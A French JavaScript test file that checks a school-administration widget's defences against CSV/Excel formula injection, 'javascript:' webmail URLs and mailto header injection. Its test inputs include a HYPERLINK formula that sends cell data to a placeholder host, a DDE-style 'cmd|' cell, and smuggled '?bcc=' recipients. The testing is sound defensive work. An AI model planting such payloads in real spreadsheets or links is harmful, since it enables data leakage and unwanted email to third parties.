// Banc alpha 0.73.5 (lot 5, sorties de données) : cellules CSV neutralisées (= + - @), export Excel en texte, adresse du webmail contrôlée,
// liens mailto et destinataires seulement pour des adresses bien formées, destinataires par défaut propres à chaque personne.
const path = require('path');
const { creer, sleep } = require('./banc.js');
const { js, html, resultats: RESULTATS } = require('./fichiers.js');
const OUT = path.join(RESULTATS, 'a073'); require('fs').mkdirSync(OUT, { recursive: true });
let ok = 0, ko = 0; const verifier = (cond, lib, detail = '') => { if (cond) { ok++; console.log('  ✓', lib); } else { ko++; console.log('  ✗', lib, detail ? '→ ' + String(detail).slice(0, 600) : ''); } };
const titre = t => console.log(`\n■ ${t}`);
// octets du fichier, marque d'ordre comprise (readAsText la retirerait)
const lireBlob = (E, b) => new Promise((res, rej) => { const r = new E.w.FileReader(); r.onload = () => res(Buffer.from(r.result).toString('utf8')); r.onerror = rej; r.readAsArrayBuffer(b); });

(async () => {
  const A = creer({ js, html, sortie: OUT }); await A.demarrer(); await sleep(700);
  const I = s => A.w.__W.evalInterne(s), J = s => JSON.parse(I(`JSON.stringify(${s})`));

  // ===================================================================
  titre('CSV : une seule fonction de cellule, formules neutralisées');
  const C = v => J(`celluleCSV(${JSON.stringify(v)})`);
  verifier(C('=1+1') === `"'=1+1"`, 'cellule « =1+1 » : apostrophe devant', C('=1+1'));
  verifier(C('-12,50') === '"-12,50"' && C('-3') === '"-3"' && J('celluleCSV(-12.5)') === '"-12.5"' && C('-1 234,50 €') === '"-1 234,50 €"' && C('-') === '"-"', 'montants négatifs « -12,50 », « -3 », -12.5, « -1 234,50 € » et tiret seul intacts');
  verifier(C('+33 6 12 34 56 78') === `"'+33 6 12 34 56 78"`, 'téléphone « +33 6… » neutralisé', C('+33 6 12 34 56 78'));
  verifier(C('@SOMME(A1)') === `"'@SOMME(A1)"` && C('  =HYPERLINK("x")') === `"'  =HYPERLINK(""x"")"` && C('\tA') === `"'\tA"` && C('\rA') === `"'\rA"` && C('-2+3+cmd|x') === `"'-2+3+cmd|x"`,
    '@, espaces puis =, tabulation, retour chariot, « -2+3… » : neutralisés ; guillemets toujours doublés');
  verifier(C('Dupont') === '"Dupont"' && C('a"b') === '"a""b"' && C(null) === '""' && J('celluleCSV(12)') === '"12"', 'texte ordinaire, guillemets, vide et nombre : comme avant');
  verifier(J('texteCSV(["A", "B"], [["=1+1", "-12,50"]])') === '﻿"A";"B"\r\n"\'=1+1";"-12,50"', 'texteCSV : marque d’ordre, point-virgule, fins de ligne Windows');
  // telechargerCSV (une vingtaine d'exports) et exporterCSV (tableaux de travail) produisent le même fichier
  // alpha 0.73.11 (P129) : dans le fichier, un numéro français « +33 … » est d'abord écrit « 0… » (sans « + », donc sans apostrophe) ; un numéro
  // étranger garde son « + » et l'apostrophe. La cellule seule (celluleCSV, ci-dessus) neutralise toujours « +33 6… » : la protection n'est pas assouplie.
  let n = A.fichiers.length; I('telechargerCSV("Essai", ["Nom", "Montant"], [["=1+1", "-12,50"], ["+33 6 00 00 00 00", -3], ["+44 20 7946 0958", -3]])'); await sleep(100);
  const f1 = A.fichiers.slice(n).find(f => f.type === 'csv'), t1 = f1 ? await lireBlob(A, f1.blob) : '';
  verifier(f1 && f1.nom === 'Essai.csv' && t1 === '﻿"Nom";"Montant"\r\n"\'=1+1";"-12,50"\r\n"06 00 00 00 00";"-3"\r\n"\'+44 20 7946 0958";"-3"',
    'telechargerCSV : cellules neutralisées dans le fichier ; numéro français écrit « 06 … » sans apostrophe, numéro étranger « +44 … » neutralisé (P129)', JSON.stringify(t1));
  const dossier = J('S.eleves.find(e => estInscrit(e))[COL.dossier]');
  I(`window.__T = { id: 99999, nom: 'Essai: tableau', cible: 'eleves', eleves: [${JSON.stringify(dossier)}], classes: [], regimes: [], sources: [], colonnes: [{ id: 'c1', nom: '=1+1', type: 'texte' }, { id: 'c2', nom: 'Montant', type: 'texte' }] };
    S.valeurs.set(cleValeurTableau(99999, ${JSON.stringify(dossier)}, 'c1'), { valeur: '=HYPERLINK("https://exemple.invalid/?"&A1,"clic")' }); S.valeurs.set(cleValeurTableau(99999, ${JSON.stringify(dossier)}, 'c2'), { valeur: '-12,50' });`);
  n = A.fichiers.length; I('exporterCSV(window.__T)'); await sleep(100);
  const f2 = A.fichiers.slice(n).find(f => f.type === 'csv'), t2 = f2 ? await lireBlob(A, f2.blob) : '';
  // P98 (alpha 0.73.13) : le CSV d'un tableau de travail porte le même nom que son export Excel (nomDeFichier) : « Essai_tableau.csv » (avant : « Essai_ tableau.csv »)
  verifier(f2 && f2.nom === 'Essai_tableau.csv' && t2.startsWith('﻿"\'=1+1";"Montant"\r\n"\'=HYPERLINK(""https://exemple.invalid/?""&A1,""clic"")";"-12,50"'), 'exporterCSV (tableau de travail) : en-tête et valeur neutralisés, montant intact, nom de fichier nettoyé', JSON.stringify(t2).slice(0, 300));
  verifier(!/cell = v =>/.test(js) && (js.match(/replace\(\/"\/g, '""'\)/g) || []).length === 1, 'plus aucune autre fonction de cellule CSV dans le widget');

  // ===================================================================
  titre('Excel (SheetJS) : une chaîne qui commence par = reste une chaîne');
  const XLSX = require('xlsx');
  const ws = XLSX.utils.aoa_to_sheet([['=1+1', '-12,50', -12.5]]);
  const rel = XLSX.read(XLSX.write({ SheetNames: ['F'], Sheets: { F: ws } }, { type: 'buffer', bookType: 'xlsx' }), { type: 'buffer', cellFormula: true }).Sheets.F;
  verifier(ws.A1.t === 's' && !ws.A1.f && ws.B1.t === 's' && ws.C1.t === 'n' && rel.A1.t === 's' && rel.A1.v === '=1+1' && !rel.A1.f, 'aoa_to_sheet : « =1+1 » de type s, sans formule, y compris après écriture et relecture du fichier');
  // SheetJS se charge à la première demande : un premier export le fait venir, le second est capté
  if (!J('!!(window.XLSX && window.XLSX.utils)')) { I('excelTableau(window.__T)'); await sleep(2500); }
  let classeur = null; I('window.__wb = null; window.XLSX = { ...window.XLSX, writeFile: wb => { window.__wb = wb; } }'); I('excelTableau(window.__T)'); await sleep(300);
  classeur = A.w.__wb;
  const feuille = classeur && classeur.Sheets[classeur.SheetNames[0]];
  verifier(feuille && feuille.A1.t === 's' && feuille.A1.v === '=1+1' && !feuille.A1.f && feuille.A2.t === 's' && /^=HYPERLINK/.test(feuille.A2.v) && !feuille.A2.f, 'excelTableau : en-tête et valeur « =… » écrits en texte (type s), jamais en formule',
    feuille ? JSON.stringify([feuille.A1, feuille.A2]) : 'pas de classeur');

  // ===================================================================
  titre('Webmail : adresse contrôlée partout');
  const DEF = J('MESSAGERIE_DEFAUT.url'), U = u => J(`urlBnum(${JSON.stringify(u)})`);
  verifier(U('javascript:alert(1)') === DEF && U(' JavaScript:alert(1)//https://x.fr') === DEF, 'webmail « javascript: » refusé : adresse d’origine');
  verifier(U('http://mel.exemple.fr/bureau/') === DEF && U('https://moi:secret@mel.exemple.fr/') === DEF && U('https://mel.exemple.fr/?_to=x@y.fr') === DEF && U('https://mel.exemple.fr/#a') === DEF
    && U('https://mel_exemple/') === DEF && U('https://localhost/') === DEF && U('data:text/html,x') === DEF && U('') === DEF && J('urlBnum(null)') === DEF,
  'refusés aussi : http, identifiants dans l’adresse, paramètres, ancre, hôte invalide, data:, vide');
  verifier(U('https://mel.exemple.fr/bureau/') === 'https://mel.exemple.fr/bureau/' && U(DEF) === DEF, 'adresse https ordinaire acceptée');
  const lb = J('lienBnum({ url: "javascript:alert(1)", mode: "extwin" }, "a@exemple.fr?bcc=x@y.org, b@exemple.fr", "", "Objet", "Texte", "c@exemple.fr")');
  verifier(lb.startsWith(DEF.replace(/\/?$/, '/') + '?_task=mail') && /&_to=b%40exemple\.fr&/.test(lb) && /&_bcc=c%40exemple\.fr$/.test(lb) && !/y\.org/.test(lb), 'lienBnum : repasse par urlBnum ; adresse « ?bcc= » écartée des destinataires', lb.slice(0, 300));

  // Modale « Signaler » : adresse saisie refusée, hôte affiché, destinataire piégé écarté
  A.ouvrir('modifs'); await sleep(400);
  I('S.mMail = [(S.journal || [])[0] ? S.journal[0].id : 0]; S.mBrouillon = null; vueModifs()'); await sleep(300);
  const champUrl = A.d.querySelector('#mail-url');
  if (champUrl) {
    champUrl.value = 'javascript:alert(1)'; champUrl.dispatchEvent(new A.w.Event('input', { bubbles: true })); await sleep(100);
    const da = A.d.querySelector('[data-mail="a"]'); da.value = 'agent@exemple.fr, parent@exemple.fr?bcc=pirate@exemple.org'; da.dispatchEvent(new A.w.Event('input', { bubbles: true })); await sleep(100);
    const hb = A.d.querySelector('#mail-bnum').getAttribute('href'), hm = A.d.querySelector('#mail-mailto').getAttribute('href');
    verifier(hb.startsWith(DEF.replace(/\/?$/, '/')) && A.d.querySelector('#mail-bnum-accueil').getAttribute('href') === DEF && /refusée/.test(A.d.querySelector('#mail-hote').textContent)
      && A.d.querySelector('#mail-hote').textContent.includes(new URL(DEF).host), 'signalement : « javascript: » saisi → lien vers l’adresse d’origine, hôte affiché, refus signalé');
    verifier(/^mailto:agent@exemple\.fr\?/.test(hm) && !/pirate/.test(hm) && !/pirate/.test(hb) && !A.d.querySelector('#mail-refus').hidden && /parent@exemple\.fr\?bcc/.test(A.d.querySelector('#mail-refus').textContent),
      'signalement : l’adresse « …?bcc=… » reste hors des liens et est signalée', hm.slice(0, 200));
  } else verifier(false, 'modale de signalement ouverte');

  // ===================================================================
  titre('mailto : adresse vérifiée avant tout lien');
  const S_ = m => J(`adresseMailSure(${JSON.stringify(m)})`), L = m => J(`lienMail(${JSON.stringify(m)})`);
  verifier(S_('a@b.fr?bcc=x') === '' && !/<a /.test(L('a@b.fr?bcc=x')) && L('a@b.fr?bcc=x') === 'a@b.fr?bcc=x', 'mailto avec « a@b.fr?bcc=x » refusé : texte affiché sans lien');
  verifier(['a@b.fr&cc=x@y.fr', 'a@b.fr#x', 'a@b.fr,b@c.fr', 'a@b.fr;b@c.fr', 'a@b.fr\nBcc: x@y.fr', 'a b@c.fr', 'pas-une-adresse', 'a@b', 'Nom <a@b.fr?bcc=x@y.fr>', 'a@b.fr>', '<a@b.fr', 'x@y.fr <a@b.fr>', `${'x'.repeat(65)}@b.fr`, `a@${'b'.repeat(250)}.fr`, 'javascript:a@b.fr'].every(m => S_(m) === ''),
    'refusés aussi : & # , ; retour à la ligne, espace, sans domaine, chevrons, trop long, « javascript: »');
  verifier(S_(' Prenom.Nom+ecole@Exemple-Lycee.fr ') === 'Prenom.Nom+ecole@Exemple-Lycee.fr' && L('parent@exemple.fr') === '<a href="mailto:parent@exemple.fr">parent@exemple.fr</a>' && L('') === '',
    'adresse ordinaire : lien mailto comme avant');
  verifier(S_('Secrétariat <secretariat@lycee.fr>') === 'secretariat@lycee.fr' && S_("o'neil@exemple.fr") === "o'neil@exemple.fr" && L("o'neil@exemple.fr") === '<a href="mailto:o&#39;neil@exemple.fr">o&#39;neil@exemple.fr</a>',
    'acceptés : « Nom <adresse> » (adresse seule gardée) et apostrophe avant @ (échappée dans la page)');
  const lm = J('lienMailto("a@b.fr?bcc=x@y.fr", "c@d.fr", "Objet", "Texte", "ok@e.fr, mauvais@e.fr?cc=z@z.fr")');
  verifier(lm.startsWith('mailto:?cc=c%40d.fr&subject=Objet') && /&bcc=ok%40e\.fr$/.test(lm) && !/x@y|x%40y|z%40z|z@z/.test(lm), 'lienMailto : adresses piégées écartées (à, copie cachée)', lm);
  // Fiche élève : l'adresse piégée de la famille s'affiche sans lien
  const e0 = J('(() => { const e = S.eleves.find(e => estInscrit(e)); return { id: e.id, col: COL.email }; })()');
  I(`(() => { const e = S.eleves.find(x => x.id === ${e0.id}); e[COL.email] = 'eleve@exemple.fr?bcc=pirate@exemple.org'; e[RESP(1).email] = 'parent@exemple.fr'; })()`);
  A.ouvrir('eleves'); await sleep(200); I(`ouvrirFiche(${e0.id}, 'eleve')`); await sleep(400);
  const liensFiche = [...A.d.querySelectorAll('#fiche a[href^="mailto:"]')].map(a => a.getAttribute('href'));
  verifier(/pirate@exemple\.org/.test(A.T('#fiche')) && !liensFiche.some(h => /pirate/.test(h)), 'fiche : adresse piégée affichée en texte, sans lien', JSON.stringify(liensFiche));
  I(`ouvrirFiche(${e0.id}, 'familles')`); await sleep(400);
  verifier([...A.d.querySelectorAll('#fiche a[href^="mailto:"]')].some(a => a.getAttribute('href') === 'mailto:parent@exemple.fr'), 'fiche › Familles : adresse valable toujours cliquable');

  // ===================================================================
  titre('Destinataires par défaut : propres à chaque personne');
  const moiAvant = J('S.moi'); I('S.moi = "agent@exemple.fr"'); const moi = J('S.moi');
  I('window.__m = { url: MESSAGERIE_DEFAUT.url, a: "commun@exemple.fr", cc: "copie@exemple.fr", parPersonne: { "autre@exemple.fr": { a: "autre-dest@exemple.fr", cc: "" } } }');
  verifier(moi && J('destinatairesDefaut(window.__m).a') === 'commun@exemple.fr' && J('destinatairesDefaut(window.__m).cc') === 'copie@exemple.fr', 'compte reconnu sans réglage personnel : anciens destinataires communs proposés (rien ne disparaît à la mise à jour)', moi);
  I(`window.__m.parPersonne[S.moi] = { a: 'moi-dest@exemple.fr', cc: 'moi-cc@exemple.fr' }`);
  verifier(J('destinatairesDefaut(window.__m).a') === 'moi-dest@exemple.fr' && J('destinatairesDefaut(window.__m).cc') === 'moi-cc@exemple.fr', 'compte reconnu : ses propres destinataires');
  verifier(J('(() => { const m = S.moi; S.moi = null; const r = destinatairesDefaut(window.__m); S.moi = m; return r.a; })()') === 'commun@exemple.fr', 'compte non reconnu : ancien réglage commun');
  // « Marquer comme signalé » : l'adresse du Bnum ne se mémorise que si « Mémoriser » est coché ; les destinataires vont sous l'adresse de la personne
  const signaler = async (url, a, garder) => { I('S.mMail = [S.journal[S.journal.length - 1].id]; S.mBrouillon = null; vueModifs()'); await sleep(300);
    const u = A.d.querySelector('#mail-url'), d = A.d.querySelector('[data-mail="a"]'); if (!u || !d) return false;
    u.value = url; u.dispatchEvent(new A.w.Event('input', { bubbles: true })); d.value = a; d.dispatchEvent(new A.w.Event('input', { bubbles: true }));
    A.d.querySelector('#mail-defaut').checked = garder; A.d.querySelector('#mail-marquer').click(); await sleep(1200); return true; };
  I(`assurerTablesSuivi().then(() => appliquerActions([['AddRecord', T_JOU, null, { Dossier: '', Eleve: 'ESSAI Élève', Classe: '', Champ: 'Essai', Colonne: '', Ancienne_valeur: 'a', Nouvelle_valeur: 'b', Origine: 'Banc', Date_effet: '', Saisi_le: new Date().toISOString() }]])).then(chargerSuivi)`);
  await sleep(800); A.ouvrir('modifs'); await sleep(300);
  await signaler('https://autre.exemple.fr/bureau/', 'agent@exemple.fr', false);
  verifier(J('S.messagerie.url') === DEF && !J('S.messagerie.parPersonne || null'), 'sans « Mémoriser » : ni l’adresse du Bnum ni les destinataires ne sont enregistrés pour tous', JSON.stringify(J('S.messagerie')));
  await signaler('https://autre.exemple.fr/bureau/', 'agent@exemple.fr, faux@x.fr?bcc=y@z.fr', true);
  verifier(J('S.messagerie.url') === 'https://autre.exemple.fr/bureau/' && J('(S.messagerie.parPersonne || {})["agent@exemple.fr"]').a === 'agent@exemple.fr' && !J('S.messagerie.a || ""'),
    'avec « Mémoriser » : adresse https enregistrée, destinataires sûrs rangés sous l’adresse de la personne', JSON.stringify(J('S.messagerie')));
  await signaler('javascript:alert(1)', 'agent@exemple.fr', true);
  verifier(J('S.messagerie.url') === DEF, '« javascript: » mémorisé : c’est l’adresse d’origine qui est enregistrée');
  I(`S.moi = ${JSON.stringify(moiAvant)}`);

  const erreurs = A.erreurs.filter(x => !/Lecture incomplète|Journal des consultations/.test(x.msg));
  verifier(!erreurs.length, 'aucune exception', erreurs.map(x => x.msg).join(' | '));
  console.log(`\n${ok} vérifications réussies, ${ko} en échec`);
  process.exit(ko ? 1 : 0);
})().catch(e => { console.error(e); process.exit(2); });
